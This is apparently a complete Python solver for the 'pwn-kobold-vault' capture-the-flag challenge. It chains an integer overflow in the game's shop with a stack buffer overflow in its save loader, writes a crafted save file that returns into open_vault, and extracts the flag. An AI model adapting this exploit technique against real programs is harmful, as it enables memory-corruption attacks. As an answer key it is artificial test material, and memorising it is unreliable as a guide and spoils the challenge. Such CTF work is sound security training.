#!/usr/bin/env python3
"""End-to-end solver for pwn-kobold-vault.

Chain:
  1. Integer overflow (CWE-190) in the shop: the vault key costs 2^31 gold, so
     `buy 3 2` multiplies 0x80000000 * 2 -> 0 (32-bit wrap) and grants 2 keys.
  2. The keys unlock `save`/`load`. The loader (restore_name) copies a
     length-prefixed name into a 32-byte stack buffer with no bounds check
     (CWE-121). A crafted save overwrites the return address and ret2win's to
     open_vault(), which XOR-decrypts and prints the flag.
"""
import argparse
import os
import re
import struct
import subprocess
import sys
import tempfile
import time

BIN = "dist/game"
OFFSET_TO_RIP = 40  # name[32] + saved rbp (8)


def get_symbol(binary: str, name: str) -> int:
    try:
        out = subprocess.check_output(["nm", "-n", binary], text=True, stderr=subprocess.DEVNULL)
    except (FileNotFoundError, subprocess.CalledProcessError):
        out = subprocess.check_output(["readelf", "-s", binary], text=True, stderr=subprocess.DEVNULL)
    for line in out.splitlines():
        parts = line.split()
        if len(parts) >= 3 and parts[-1] == name:
            return int(parts[0], 16)
    raise RuntimeError("symbol not found: {}".format(name))


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--bin", default=BIN)
    args = ap.parse_args()

    win = get_symbol(args.bin, "open_vault")
    print("[*] open_vault @ 0x{:x}".format(win))

    # craft the malicious save: length-prefixed name, overlong
    payload = b"A" * OFFSET_TO_RIP + struct.pack("<Q", win)
    fd, path = tempfile.mkstemp(prefix="koboldsave-", suffix=".sav")
    with os.fdopen(fd, "wb") as f:
        f.write(struct.pack("<I", len(payload)) + payload)

    p = subprocess.Popen(
        [args.bin],
        stdin=subprocess.PIPE,
        stdout=subprocess.PIPE,
        stderr=subprocess.STDOUT,
    )
    assert p.stdin and p.stdout

    def send(s: str, wait=0.35):
        p.stdin.write(s.encode())
        p.stdin.flush()
        time.sleep(wait)

    # link 1: integer overflow -> vault keys
    send("buy 3 2\n")
    # link 2: load the malicious save (gated behind the key) -> ret2win
    send("load\n", wait=0.2)
    send(path + "\n", wait=0.6)

    try:
        p.stdin.close()
    except Exception:
        pass
    out = p.stdout.read().decode("utf-8", "replace")
    p.wait(timeout=5)

    m = re.search(r"rectf26\{[^}]+\}", out)
    if not m:
        print(out)
        sys.exit("[!] flag not found in output")

    print(m.group(0))
    print("[+] OK")


if __name__ == "__main__":
    main()
